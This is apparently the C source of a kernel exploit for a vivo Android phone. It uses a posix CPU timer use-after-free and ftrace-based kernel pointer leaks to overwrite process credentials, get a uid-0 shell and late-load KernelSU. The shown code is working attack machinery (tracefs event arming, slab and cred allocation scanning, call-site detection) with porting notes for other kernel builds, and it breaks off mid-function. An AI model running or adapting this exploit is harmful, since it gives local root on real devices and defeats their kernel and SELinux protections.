/*
 * CVE-2026-98260 posix cpu timers: uid-0 shell + KernelSU late-load
 * Target : vivo PD2571, firmware 15 / Android 16 userland
 * Kernel : 6.1.145-android14-11-maybe-dirty
 * SELinux: Enforcing
 * Patches: absent
 * Mitig. : KASLR=on SMEP=on SMAP=on PAN=on; KASAN compiled but disabled
 *
 * Adapted from woshigenm/CVE-2026-98260 (MIT) and the other 98260 ports.
 * The trigger, slab layout and offsets are the same; the do_timer_create
 * call site and the tracefs event ids are per-build and are re-derived here.
 *
 * Two endgames:
 *
 *   default / shell / verify
 *     One zero write to the child's real cred clears uid/gid.  The child
 *     calls setuid(0) and execs sh -> uid 0 in u:r:shell:s0.  This is a
 *     shell-domain root with only the bounding-set capabilities.
 *
 *   fake
 *     Point task->cred at a fake full-capability cred in the reclaimed
 *     order-1 page, then fix uid/gid.  The child forks a worker; fork's
 *     prepare_creds() normalizes cred/real_cred and allocates a real SELinux
 *     blob.  The worker execs ksud late-load, which resolves the installed
 *     manager's libksud.so and loads the matching android14-6.1 module.
 *     The parent exits once the handoff is verified, closing the socket
 *     buffers that held the fake cred page.
 *
 * The trigger leaves a stale timerqueue node behind whenever a plant wins the
 * UAF but the spray fails to reclaim the page: the zombie is then held on
 * purpose and the run exits non-zero, because reaping an uncontrolled node
 * panics this kernel.  Reboot is the only cleanup for that case; a run that
 * fails without holding a node simply exits and can be retried as-is.  Event
 * ids and the linear-map base are discovered at runtime; the tracefs metadata
 * files are not readable from the shell domain.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdarg.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdatomic.h>
#include <time.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/stat.h>
#include <sys/utsname.h>
#if defined(__ANDROID__)
#include <sys/system_properties.h>
#endif

#define TR "/sys/kernel/tracing"
#define CPU_TRIG 2
#define NTIMERS 4096
#define VICTIM_IDX 2048
#define PREFILL_TIMERS 4096
#define VMA_COUNT 50000
#define HELPER_STACK (1 << 20)
#define LOCKERS 3
#define PAGE 4096UL
#define SOCKBUF 8192
#define MIN_PAGE_PAIRS 64
/* leak_cred waits this long for the exec'd child's hello before it stops the
 * trace; the child normally answers within tens of milliseconds. */
#define HELLO_WAIT_MS 2000

/* ---- per-build constants -----------------------------------------------
 *
 * Everything that describes one kernel image lives in profiles.h, selected
 * with -DIC_PROFILE_<name> (default: PD2571).  Porting to another build
 * means re-deriving all four groups:
 *   - static addresses  = /proc/kallsyms minus slide,
 *                         slide = _text - KIMAGE_TEXT_BASE
 *   - struct offsets    = /sys/kernel/btf/vmlinux
 *   - call-site low21   = disassemble the extracted arm64 Image and read the
 *                         return site of the alloc call, then confirm it
 *                         against a live ftrace capture
 *   - tracefs event ids = image properties too, but they are discovered at
 *                         run time and never hardcoded here
 *
 * The static column is only valid while KIMAGE_TEXT_BASE keeps its default;
 * g_slide is measured at run time from the timer alloc site, so a different
 * link base shifts every static address consistently and cancels out.
 */
#include "profiles.h"
#include "ic_syms.h"
#include "extra_syms.h"

/* ---- dynamic profile overrides -------------------------------------------
 *
 * Everything below used to come exclusively from the compile-time profile
 * (one binary per kernel build).  The extended ic-syms table can now carry
 * the same numbers as off.* keys (parsed by ic_geo_load), which lets one
 * generic binary run against any kernel whose table was parsed from its
 * boot image.  Each accessor prefers the table value and falls back to the
 * compiled profile constant, so a profile-matched run behaves exactly as
 * before.  The STATIC_* link addresses stay compile-time only: they are
 * valid for the profile's kernel (g_static_ok), never for a table-driven
 * foreign kernel, which uses the table's link addresses + measured slide.
 */
static struct ic_geo g_geo;
#define G_TIMER_ALLOC   (g_geo.timer_alloc ? g_geo.timer_alloc : TIMER_ALLOC)
#define G_CRED_REQ      (g_geo.cred_req ? g_geo.cred_req : CRED_REQ)
#define G_CRED_ALLOC    (g_geo.cred_alloc ? g_geo.cred_alloc : CRED_ALLOC)
#define G_TASK_ALLOC_BYTES \
        (g_geo.task_alloc_bytes ? g_geo.task_alloc_bytes : TASK_ALLOC_BYTES)
#define G_TASK_CRED     (g_geo.task_cred ? g_geo.task_cred : OFF_TASK_CRED)
#define G_CRED_UID_OFF  (g_geo.cred_uid ? g_geo.cred_uid : CRED_UID_OFF)
#define G_CAP_INH       (g_geo.cap_inh ? g_geo.cap_inh : OFF_CRED_CAP_INH)
#define G_CAP_PERM      (g_geo.cap_perm ? g_geo.cap_perm : OFF_CRED_CAP_PERM)
#define G_CAP_EFF       (g_geo.cap_eff ? g_geo.cap_eff : OFF_CRED_CAP_EFF)
#define G_CAP_BSET      (g_geo.cap_bset ? g_geo.cap_bset : OFF_CRED_CAP_BSET)
#define G_CAP_AMB       (g_geo.cap_amb ? g_geo.cap_amb : OFF_CRED_CAP_AMB)
#define G_CRED_SECURITY (g_geo.cred_security ? g_geo.cred_security \
                                             : OFF_CRED_SECURITY)
#define G_CRED_USER     (g_geo.cred_user ? g_geo.cred_user : OFF_CRED_USER)
#define G_CRED_USER_NS  (g_geo.cred_user_ns ? g_geo.cred_user_ns \
                                            : OFF_CRED_USER_NS)
#define G_CRED_UCOUNTS  (g_geo.cred_ucounts ? g_geo.cred_ucounts \
                                            : OFF_CRED_UCOUNTS)
#define G_CRED_GROUP_INFO \
        (g_geo.cred_group_info ? g_geo.cred_group_info : OFF_CRED_GROUP_INFO)
#define G_TP_FUNCS_OFF  (g_geo.tp_funcs ? g_geo.tp_funcs : TP_FUNCS_OFF)
/* Where the freed rb_node (and therefore the reclaimed fake cred) sits
 * inside the timer object: offsetof(struct k_itimer, node), 0x78 on every
 * 6.1 GKI build verified so far. */
#define G_TIMER_NODE_OFF \
        (g_geo.timer_node_off ? g_geo.timer_node_off : 0x78ULL)
#define G_FULLCAP       (g_geo.fullcap ? g_geo.fullcap : FULLCAP)
#define G_SELINUX_BLOB_OFF \
        (g_geo.selinux_blob_off ? g_geo.selinux_blob_off : SELINUX_BLOB_OFF)
#define G_SELINUX_SID_KERNEL \
        ((unsigned)(g_geo.selinux_sid_kernel ? g_geo.selinux_sid_kernel \
                                            : SELINUX_SID_KERNEL))

static int g_timer_site_kind = 0;
/* Runtime-detected do_timer_create call site.  The low 21 bits are a
 * per-build constant (the KASLR slide is 2 MiB aligned and does not touch
 * them) and every k_itimer allocation record carries bytes_req==G_TIMER_ALLOC,
 * so the trigger does not depend on a profile match.  When the detected
 * site differs from the profile, the static addresses (slide, TP, SELinux)
 * are left unused and only the runtime-only shell path can run. */
static unsigned long long g_timer_site_low = TIMER_SITE_LOW21;
static int g_static_ok = 1;
static int detect_timer_site(const unsigned char *b, size_t n, int pid);

/* vivo vr.ko: __tracepoint_sys_exit, funcs at +0x40 on this ABI.  Layout
 * confirmed two ways: BTF (name@0x00 ... funcs@0x40) and the Image itself
 * (the +0x00 qword points at the "sys_exit" string, +0x40 is the only NULL
 * callback slot).  A newer kernel that grows another member before funcs
 * shifts this -- re-check against BTF after any kernel bump. */
static void logf(const char *fmt, ...);
#define KSU_PKG "me.weishu.kernelsu"

/* Manager package the final launch targets.  The App passes the manager it
 * detected (SukiSU Nova is com.sukisu.nova, KernelSU Next, ...) through
 * IC_KSU_PKG; IC_KSU_NO_LAUNCH=1 leaves the launch to the App, which has the
 * launcher intent resolved already.  Only package-name characters are
 * accepted because the value ends up in a shell command. */
static const char *ksu_pkg(void)
{
    const char *p = getenv("IC_KSU_PKG");

    if (!p || !*p)
        return KSU_PKG;
    for (const char *c = p; *c; c++)
        if (!((*c >= 'a' && *c <= 'z') || (*c >= 'A' && *c <= 'Z') ||
              (*c >= '0' && *c <= '9') || *c == '.' || *c == '_'))
        {
            logf("[!] IC_KSU_PKG has unusable characters; using " KSU_PKG "\n");
            return KSU_PKG;
        }
    return p;
}

#define CHILD_HELLO 0x52445931
#define CHILD_MAGIC 0x50474552

struct child_report
{
    int magic;
    int uid, euid;
    int setuid_ret, setuid_errno;
    int ruid, reuid, rsuid;
};

static _Atomic int g_go, g_stop, g_locker_started, g_locker_cpu;
static _Atomic int g_exec_tid, g_target_tgid;
/* Declared before exec_thread/killer_fn: both log a stage timestamp. */
static long g_t0;
static long now_ms(void);
static void *g_frag_base;
static size_t g_frag_len;
static int g_ready_w = -1, g_ack_r = -1, g_tid_w = -1;
static int g_timer_go_r = -1, g_timer_go_w = -1;
static int g_cpu = CPU_TRIG;
static unsigned long long g_base;
static unsigned long long g_rel_static, g_rel_off;
/* Runtime symbols from /proc/kallsyms, when the shell domain can read them.
 * vivo normally masks the addresses (kptr_restrict), but when it does not
 * this removes every per-build constant from the de-tag step. */
static unsigned long long g_text_runtime, g_tp_runtime, g_selinux_runtime;
static unsigned long long g_tp_link, g_selinux_link;
static unsigned long long g_root_user_link, g_init_user_ns_link;
static unsigned long long g_init_ucounts_link, g_init_groups_link;
static unsigned long long g_init_cred_link;
/* Absolute addresses from /proc/kallsyms when the shell domain may read it.
 * In that case the anchor tables are skipped, so the fake endgame has to take
 * these objects from kallsyms instead of falling back to zero pointers. */
static unsigned long long g_root_user_rt, g_init_user_ns_rt;
static unsigned long long g_init_ucounts_rt, g_init_groups_rt, g_init_cred_rt;
static int g_rel_mode;
static unsigned long long g_slide;
static unsigned long long g_rel_abs;
/* mode 3 (word write): the literal 8-byte value rb_erase stores at the
 * target. Only the pipe-physrw path uses this. */
static unsigned long long g_rel_word;
static int g_held;
static int g_fake_stage;
static int g_exec_payload; /* ksu mode: run PAYLOAD_CMD as the fake-cred root */
static int g_physrw;        /* physrw mode: pipe window instead of a fake cred */
static int g_post_permissive; /* IC_POST_CHAIN=permissive: stop after SELinux + vr */
static int g_cred_sig_adopted; /* discovery replaced the table's cred_req */
static int g_full_shell;
static int g_root_ok;
static int g_diag;
static unsigned long long g_child_task;
static unsigned g_t_page_alloc, g_t_page_free;
/* Event ids read from the per-event `id` files (0 = unreadable; the layout
 * scanners then keep their historical unfiltered behaviour). Used to keep
 * kmem:kmalloc records (identical payload layout, see physrw_kmalloc_events)
 * from poisoning the kmem_cache_alloc scans when a ksu handoff in this boot
 * pre-armed the kmalloc events for a pipe-physrw follow-up. */
static unsigned g_t_kmem_alloc, g_t_kmalloc, g_t_kmalloc_node;
/* Name of the built-in anchor table picked for this build ("none" when the
 * build has no table and nothing came from kallsyms / ic-syms.txt). */
static const char *g_anchor_table = "none";

static void logf(const char *fmt, ...);

static void slab_usage(const char *tag)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char line[256];

    if (!f)
        return;
    while (fgets(line, sizeof(line), f))
    {
        unsigned active = 0, total = 0;

        if (strncmp(line, "posix_timers_cache", 18))
            continue;
        if (sscanf(line, "posix_timers_cache %u %u", &active, &total) == 2)
            logf("[slab] %s active=%u total=%u\n", tag, active, total);
        break;
    }
    fclose(f);
}

static void logf(const char *fmt, ...)
{
    va_list ap;
    char buf[1024];
    int saved_errno = errno;

    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    fputs(buf, stdout);
    fflush(stdout);
    errno = saved_errno;
}

static int wr(const char *p, const char *s)
{
    int fd = open(p, O_WRONLY);
    if (fd < 0)
        return -1;
    int r = write(fd, s, strlen(s));
    close(fd);
    return r < 0 ? -1 : 0;
}
static int g_ring_orig = -1;

static int read_ring_kb(void)
{
    int fd = open(TR "/buffer_size_kb", O_RDONLY);
    char buf[32];
    ssize_t n;

    if (fd < 0)
        return -1;
    n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return -1;
    buf[n] = '\0';
    return atoi(buf);
}

static int set_ring_kb(int kb)
{
    char buf[32];

    snprintf(buf, sizeof(buf), "%d\n", kb);
    wr(TR "/buffer_size_kb", buf);
    return read_ring_kb() >= kb;
}

static void ring_restore(void)
{
    char buf[32];

    if (g_ring_orig <= 0)
        return;
    snprintf(buf, sizeof(buf), "%d\n", g_ring_orig);
    wr(TR "/buffer_size_kb", buf);
}

static void pin(int cpu)
{
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    sched_setaffinity(0, sizeof(set), &set);
}
static unsigned u32(const unsigned char *b, size_t o)
{
    unsigned v;
    memcpy(&v, b + o, 4);
    return v;
}
static unsigned long long u64(const unsigned char *b, size_t o)
{
    unsigned long long v;
    memcpy(&v, b + o, 8);
    return v;
}

/* Tracefs per-event metadata, when this build exposes it to the shell
 * (the ids are assigned at boot and the payload scanners otherwise match
 * records by shape alone).  Returns 0 when the id file is unreadable. */
static unsigned trace_event_id(const char *event)
{
    char path[128], buf[16];
    int fd;
    ssize_t n;

    snprintf(path, sizeof(path), TR "/events/kmem/%s/id", event);
    fd = open(path, O_RDONLY);
    if (fd < 0)
        return 0;
    n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return 0;
    buf[n] = '\0';
    return (unsigned)(atoi(buf) & 0xffff);
}

/* Enable-state read-back: 1 = on, 0 = off, -1 = unreadable (missing or
 * inaccessible).  Reads are how the shell context observes tracefs state
 * even when writes are refused. */
static int trace_event_state(const char *event)
{
    char path[128], buf[8];
    int fd;
    ssize_t n;

    snprintf(path, sizeof(path), TR "/events/kmem/%s/enable", event);
    fd = open(path, O_RDONLY);
    if (fd < 0)
        return -1;
    n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return -1;
    buf[n] = '\0';
    return buf[0] == '1' ? 1 : 0;
}

static void read_kmem_event_ids(void)
{
    g_t_kmem_alloc = trace_event_id("kmem_cache_alloc");
    g_t_kmalloc = trace_event_id("kmalloc");
    g_t_kmalloc_node = trace_event_id("kmalloc_node");
    logf("[ids] kmem event ids: kmem_cache_alloc=%u kmalloc=%u "
         "kmalloc_node=%u%s\n",
         g_t_kmem_alloc, g_t_kmalloc, g_t_kmalloc_node,
         (g_t_kmem_alloc || g_t_kmalloc || g_t_kmalloc_node)
             ? ""
             : " (id files unreadable; layout scans stay unfiltered)");
}

/* kmem:kmalloc / kmem:kmalloc_node events, owned exclusively by the
 * pipe-physrw endgame window.  The pipe_buffer array is the one allocation
 * the always-on set can never see: its kcalloc() lands in __kmalloc(),
 * which fires kmem:kmalloc -- NOT the kmem:kmem_cache_alloc event the
 * rss_stat triggers arm (the first five 8-byte fields sit at identical
 * offsets in both records, so the endgame's size scan works unchanged once
 * the event is on).  Scoped per window on purpose: the default flow must
 * never carry kmalloc records, because a child's plain kmalloc(req 0xb8,
 * alloc 0xc0) would be indistinguishable from a merged cred_jar record and
 * would poison the next run's cred discovery.
 *
 * Real-device failure mode (PD2352C, 2026-12-11 log): the per-event enable
 * write returned an error while every tracing-root write (buffer_size_kb
 * resize with read-back, tracing_on, trace) succeeded in the same uid and
 * domain -- on that build the events/ tree is simply not writable, and the
 * discovery stages only ever *looked* like they armed their events because
 * the page/cache events were already on.  So the enable now goes through
 * every path that exists, prefers whichever one verifies, and reports the
 * exact errno of each failure instead of a bare boolean.
 *
 * A set_event enable outlives the process (the tracing instance is global):
 * once it succeeds, kmem:kmalloc stays armed for the rest of the boot, and
 * the disable below can be refused on builds where the events/ tree is not
 * writable.  Two consequences: the discovery stages read the event ids and
 * filter the kmem_cache_alloc scans by id (g_t_kmem_alloc, see
 * read_kmem_event_ids), so pre-armed kmalloc records can no longer poison
 * the cred discovery; and the endgame checks the armed state up front
 * (physrw_window_armed) instead of staging a window that can never
 * contain the array record. */
static int physrw_kmalloc_events(int on)
{
    int r_file, r_set, e_file = 0, e_set = 0, state;

    errno = 0;
    r_file = wr(TR "/events/kmem/kmalloc/enable", on ? "1" : "0");
    if (r_file)
        e_file = errno;
    /* set_event lives in the tracing root -- the same permission class as
     * buffer_size_kb.  Writing "kmem:kmalloc" ADDS the event to the enabled
     * set (leading '!' removes it); other events are untouched. */
    errno = 0;
    if (on)
    {
        r_set = wr(TR "/set_event", "kmem:kmalloc\n");
        if (r_set)
            e_set = errno;
    }
    else
    {
        wr(TR "/set_event", "!kmem:kmalloc\n");
        r_set = 0;
    }
    /* The rss_stat trigger mechanism the discovery stages use; harmless
     * when the trigger file is not writable on this build. */
    wr(TR "/events/kmem/rss_stat/trigger",
       on ? "enable_event:kmem:kmalloc\n" : "!enable_event:kmem:kmalloc\n");
    /* GKI 6.1 kmem.h defines no kmalloc_node event at all; a failure here
     * is expected and never fatal. */
    wr(TR "/events/kmem/kmalloc_node/enable", on ? "1" : "0");

    if (!on)
        return 0;
    state = trace_event_state("kmalloc");
    if (state == 1)
        return 0; /* verified on */
    if (state < 0 && (!r_file || !r_set))
    {
        logf("[+] physrw: kmem:kmalloc enabled (state unreadable, write "
             "rc file=%d set_event=%d)\n", r_file, r_set);
        return 0;
    }
    logf("[!] physrw: kmem:kmalloc enable failed "
         "(enable_file rc=%d errno=%d; set_event rc=%d errno=%d; state=%d); "
         "the array record will not be in the window\n",
         r_file, e_file, r_set, e_set, state);
    return -1;
}

static void enable_events(void)
{
    static const char *evs[] = {
        "enable_event:kmem:kmem_cache_alloc\n",
        "enable_event:kmem:mm_page_free\n",
        "enable_event:kmem:mm_page_alloc\n",
    };
    for (unsigned i = 0; i < sizeof(evs) / sizeof(evs[0]); i++)
        wr(TR "/events/kmem/rss_stat/trigger", evs[i]);
    /* Clear a leftover from a run that died inside its endgame window --
     * the enable outlives the process; see physrw_kmalloc_events above. */
    (void)physrw_kmalloc_events(0);
    read_kmem_event_ids();
    /* Boot-state visibility in one line: which kmem events are actually
     * on after the arm attempt (1/0/-1 = on/off/unreadable).  A "1" for
     * kmalloc means a root handoff pre-armed it for a same-boot physrw
     * run; a "0" after accepted trigger writes means this build keeps
     * the always-on set on from boot and the triggers were no-ops. */
    logf("[ids] event states: kmem_cache_alloc=%d mm_page_alloc=%d "
         "kmalloc=%d\n",
         trace_event_state("kmem_cache_alloc"),
         trace_event_state("mm_page_alloc"),
         trace_event_state("kmalloc"));
}

static void drain_cpu(int cpu)
{
    unsigned char tmp[65536];
    char path[128];
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return;
    while (read(fd, tmp, sizeof(tmp)) > 0)
        ;
    close(fd);
}
static void trace_start(void)
{
    wr(TR "/tracing_on", "0");
    wr(TR "/trace", "\n");
    drain_cpu(g_cpu);
    wr(TR "/tracing_on", "1");
}
static void trace_stop(void) { wr(TR "/tracing_on", "0"); }

static long read_cpu(int cpu, unsigned char *buf, size_t cap)
{
    char path[128];
    size_t tot = 0;
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return -1;
    while (tot < cap)
    {
        ssize_t r = read(fd, buf + tot, cap - tot);
        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    close(fd);
    return (long)tot;
}

static int is_kernel_ptr(unsigned long long v)
{
    return (v >> 48) == 0xffffULL;
}

/*
 * Raw ftrace field layout (per-boot ids have no readable metadata):
 *   kmem_cache_alloc: [i-4] pid, [i] site, [i+8] ptr, [i+16] req, [i+24] alloc
 *   mm_page_alloc/free: [i-8] type, [i-4] pid, [i] pfn, [i+8] order
 */
/* Identify this build's do_timer_create allocation call site from the
 * k_itimer records themselves (bytes_req/alloc == G_TIMER_ALLOC).  Keeps the
 * trigger working on builds whose static addresses we do not have. */
static int detect_timer_site(const unsigned char *b, size_t n, int pid)
{
    unsigned long long low[8] = {0}, cnt[8] = {0};
    int hc = 0, best = 0, k, f;

    for (size_t i = 8; i + 32 <= n; i += 4)
    {
        unsigned long long site, req, alloc, l;

        if (u32(b, i - 4) != (unsigned)pid)
            continue;
        /* kmem_cache_alloc records only (the id sits 4 bytes before
         * common_pid): a pre-armed kmem:kmalloc shares this exact payload
         * layout and would smear the low21 site vote. */
        if (g_t_kmem_alloc && (u32(b, i - 8) & 0xffff) != g_t_kmem_alloc)
            continue;
        req = u64(b, i + 16);
        alloc = u64(b, i + 24);
        if (req != G_TIMER_ALLOC && alloc != G_TIMER_ALLOC)
            continue;
        site = u64(b, i);
        if (!is_kernel_ptr(site))
            continue;
        l = site & 0x1fffffULL;
        f = 0;
        for (k = 0; k < hc; k++)
            if (low[k] == l)
            {
                cnt[k]++;
                f = 1;
                break;
            }
        if (!f && hc < 8)
        {
            low[hc] = l;
            cnt[hc] = 1;
            hc++;
        }
    }
    if (!hc)
        return 0;
    for (k = 1; k < hc; k++)
        if (cnt[k] > cnt[best])
            best = k;
    g_timer_site_low = low[best];
    if (g_timer_site_low != TIMER_SITE_LOW21 &&
        g_timer_site_low != TIMER_SITE_LOW21_2)
    {
        g_static_ok = 0;
        logf("[site] timer call site low21=%#llx differs from profile (%#llx);"
             " static addresses stay unused\n",
             g_timer_site_low, (unsigned long long)TIMER_SITE_LOW21);
    }
    else
        logf("[site] timer call site low21=%#llx matches profile\n",
             g_timer_site_low);
    return 1;
}

static int scan_timer_allocs(const unsigned char *b, size_t n, int pid,
                             unsigned long long *out, int max,
                             unsigned long long *first_site)
{
    int cnt = 0;

    for (size_t i = 8; i + 32 <= n; i += 4)
    {
        unsigned long long site, ptr;

        if (u32(b, i - 4) != (unsigned)pid)
            continue;
        /* kmem_cache_alloc records only: see detect_timer_site. */
        if (g_t_kmem_alloc && (u32(b, i - 8) & 0xffff) != g_t_kmem_alloc)
            continue;
        site = u64(b, i);
        {
            unsigned long long low = site & 0x1fffffULL;
            if (low != g_timer_site_low)
                continue;
            if (!cnt && !first_site) g_timer_site_kind = (low == TIMER_SITE_LOW21) ? 0 : 1;
        }
        ptr = u64(b, i + 8);
        if (u64(b, i + 16) != G_TIMER_ALLOC ||
            u64(b, i + 24) != G_TIMER_ALLOC || !is_kernel_ptr(ptr))
            continue;
        if (!cnt && first_site)
            *first_site = site;
        if (cnt < max)
            out[cnt++] = ptr;
    }
    return cnt;
}

static int scan_cred_allocs(const unsigned char *b, size_t n, int pid,
                            unsigned long long *site_out,
                            unsigned long long *ptr_out)
{
    int found = 0;

    for (size_t i = 16; i + 24 <= n; i += 4)
    {
        unsigned long long site, ptr;

        if (u32(b, i - 12) != (unsigned)pid)
            continue;
        /* kmem_cache_alloc records only (id = pid - 4).  With the kmalloc
         * events pre-armed for a same-boot pipe-physrw run, plain kmalloc
         * records share this exact layout and the merged cred_jar sizes
         * (0xb8/0xc0) overlap ordinary kmallocs -- without this check the
         * pair discovery above adopts a noise pair as the cred signature. */
        if (g_t_kmem_alloc && (u32(b, i - 16) & 0xffff) != g_t_kmem_alloc)
            continue;
        ptr = u64(b, i);
        if (!is_kernel_ptr(ptr) || u64(b, i + 8) != G_CRED_REQ)
            continue;
        /* The slab bucket signature: both profile and table can supply it.
         * A table that carries cred_req but no cred_alloc matches on the
         * request size alone (the exact sizeof) rather than guessing the
         * cache's padding, which would silently miss every real record. */
        if (g_geo.cred_alloc)
        {
            if (u64(b, i + 16) != g_geo.cred_alloc)
                continue;
        }
        else if (!g_geo.cred_req)
        {
            if (u64(b, i + 16) != G_CRED_ALLOC)
                continue;
        }
        site = u64(b, i - 8);
        if (!is_kernel_ptr(site))
            continue;
        if (!found)
        {
            *site_out = site;
            *ptr_out = ptr;
        }
        found++;
    }
    return found;
}

/* The child's own kmem_cache_alloc records, aggregated into distinct
 * (bytes_req, bytes_alloc) pairs with cred-plausible sizes.  Shared by the
 * failure diagnostic below and the cred-signature discovery. */
struct child_alloc_pair
{
    unsigned long long req, alloc, cnt;
};

static int collect_child_alloc_pairs(const unsigned char *b, size_t n, int pid,
                                     struct child_alloc_pair *out, int max)
{
    int hc = 0;

    for (size_t i = 16; i + 24 <= n; i += 4)
    {
        unsigned long long r, a;
        int k;

        if (u32(b, i - 12) != (unsigned)pid || !is_kernel_ptr(u64(b, i)))
            continue;
        /* kmem_cache_alloc records only: see scan_cred_allocs. */
        if (g_t_kmem_alloc && (u32(b, i - 16) & 0xffff) != g_t_kmem_alloc)
            continue;
        r = u64(b, i + 8);
        a = u64(b, i + 16);
        if (r < 0x60 || r > 0x200 || a < r)
            continue;
        for (k = 0; k < hc; k++)
            if (out[k].req == r && out[k].alloc == a)
            {
                out[k].cnt++;
                break;
            }
        if (k == hc && hc < max)
        {
            out[hc].req = r;
            out[hc].alloc = a;
            out[hc].cnt = 1;
            hc++;
        }
    }
    return hc;
}

/* Debug aid for a missed cred leak: prints the pairs above in one logf call,
 * so the line cannot interleave with the child's output.  Tells a wrong
 * cred_req in the staged table (a pair is listed, but not the expected one)
 * apart from the exec not being inside the trace window at all. */
static void log_child_alloc_sizes(const unsigned char *b, size_t n, int pid,
                                  unsigned long long want)
{
    struct child_alloc_pair pairs[16];
    char line[512];
    int hc, k, len;

    hc = collect_child_alloc_pairs(b, n, pid, pairs, 16);
    len = snprintf(line, sizeof(line),
                   "[cred] child=%d kmem_cache_alloc sizes near cred (want "
                   "req=%#llx):", pid, want);
    for (k = 0; k < hc && len > 0 && (size_t)len < sizeof(line); k++)
        len += snprintf(line + len, sizeof(line) - (size_t)len,
                        " %#llx/%#llx x%llu", pairs[k].req, pairs[k].alloc,
                        pairs[k].cnt);
    if (!hc)
        snprintf(line + len, sizeof(line) - (size_t)len, " none");
    logf("%s\n", line);
}

/* Runtime cred-signature discovery.  A fork+exec of a fresh process performs
 * exactly two cred_jar allocations (copy_creds' prepare_creds plus
 * prepare_exec_creds), and cred_jar may be a MERGED cache whose object_size
 * differs from sizeof(struct cred): the vivo 6.1.145 family has
 * sizeof(cred)=0xb0 while the merged cache reports bytes_req=0xb8, so a
 * BTF-derived table cred_req misses every record.  This picks the unique
 * cred-sized pair that occurred exactly twice; the count==2 shape is the
 * fork+exec cred signature and no other cache in that window matches it
 * (observed on the test device: 0xc8 x40, 0x100 x45, 0x108 x8, 0xd0 x3 ...).
 * Ambiguity or absence returns 0 and the run keeps the table's value. */
static int discover_cred_signature(const unsigned char *b, size_t n, int pid,
                                   unsigned long long *req_out,
                                   unsigned long long *alloc_out)
{
    struct child_alloc_pair pairs[16];
    int hc, found = -1, hits = 0;

    hc = collect_child_alloc_pairs(b, n, pid, pairs, 16);
    for (int k = 0; k < hc; k++)
    {
        if (pairs[k].cnt != 2)
            continue;
        if (pairs[k].req < 0x88 || pairs[k].req > 0x120)
            continue;
        if (pairs[k].alloc < pairs[k].req || pairs[k].alloc > pairs[k].req + 0x48)
            continue;
        found = k;
        hits++;
    }
    if (hits != 1)
        return 0;
    *req_out = pairs[found].req;
    *alloc_out = pairs[found].alloc;
    return 1;
}

static int scan_task_allocs(const unsigned char *b, size_t n, int pid,
                            unsigned long long *out)
{
    int pass, found = 0;

    /* Pass 0 filters on the profile's copy_process call site.  Builds whose
     * layout differs yield nothing there (observed: task_recs=0 on
     * 16.2.20.3 and 16.1.17.10), so pass 1 keeps only the size filter: a
     * task_struct allocation is one of the very few caches with a ~0x1500
     * object, and the record must still belong to the forking parent. */
    for (pass = 0; pass < 2; pass++)
    {
        found = 0;
        for (size_t i = 8; i + 32 <= n; i += 4)
        {
            unsigned long long site, ptr, req, alloc;

            if (u32(b, i - 4) != (unsigned)pid)
                continue;
            site = u64(b, i);
            if (!pass)
            {
                unsigned long long low = site & 0x1fffffULL;

                if (low != (g_geo.copy_process_low21 ? g_geo.copy_process_low21
                                                     : COPY_PROCESS_LOW21) &&
                    low != COPY_PROCESS_LOW21_2)
                    continue;
            }
            ptr = u64(b, i + 8);
            req = u64(b, i + 16);
            alloc = u64(b, i + 24);
            if (!is_kernel_ptr(ptr))
                continue;
            /* task_struct_cachep rounds 0x1440 to 0x1640 on this build. */
            if (req != G_TASK_ALLOC_BYTES && alloc != G_TASK_ALLOC_BYTES &&
                req != 0x1440 && alloc != 0x1440 &&
                req != 0x1640 && alloc != 0x1640)
                continue;
            *out = ptr;
            found++;
        }
        if (found)
            break;
    }
    return found;
}

static int scan_page_free(const unsigned char *b, size_t n,
                          unsigned long long pfn)
{
    for (size_t i = 16; i + 12 <= n; i += 4)
    {
        if (u64(b, i) != pfn || (int)u32(b, i + 8) != 1)
            continue;
        if ((u32(b, i - 8) & 0xffff) == g_t_page_free)
            return 1;
    }
    return 0;
}

struct page_pair
{
    unsigned long long pfn;
    unsigned alloc_type, free_type, hits;
};

/*
 * Page event ids are assigned at boot and the tracefs metadata is root-only.
 * Allocate/free anonymous pages and pair the same pfn: first alloc, then free.
 */
static int discover_page_types(unsigned char *raw)
{
    struct page_pair pairs[2048];
    int np = 0, me = getpid();
    size_t len = 1024 * PAGE;
    unsigned char *m;
    long n;
    char prev_buf[32];

    /* Zeroed on purpose.  This stack array used to be left uninitialised, and
     * `free_type` is only ever written when a pfn is seen a *second* time --
     * every other slot therefore held garbage, which sailed through the
     * "free_type != 0" filter below and won the hits vote.  Seen in practice
     * as page_free=0x63617274 ("cart" from the previous stack frame), after
     * which every free-detection scan silently failed and the plant never saw
     * its own page come back. */
    memset(pairs, 0, sizeof(pairs));

    trace_stop();
    wr(TR "/trace", "\n");
    for (int c = 0; c < 8; c++)
        drain_cpu(c);

    /* The ring buffer default is small (well under a megabyte per CPU on some
     * builds), and event discovery maps 4 MB of anon pages at once -- the
     * alloc/free pairs fall off the back of the ring before the reader drains
     * it, discovery comes back with a handful of pairs, and MIN_PAGE_PAIRS
     * then (correctly) refuses to proceed.  That reads as "the exploit stopped
     * working" when in fact only the ring was too small.
     *
     * The previous size is read first and put back after the capture: this is
     * per-CPU state, so leaving 16 MB/CPU behind pins that much kernel memory
     * for the rest of the boot. */
    {
        int pfd = open(TR "/buffer_size_kb", O_RDONLY);
        ssize_t pn = -1;

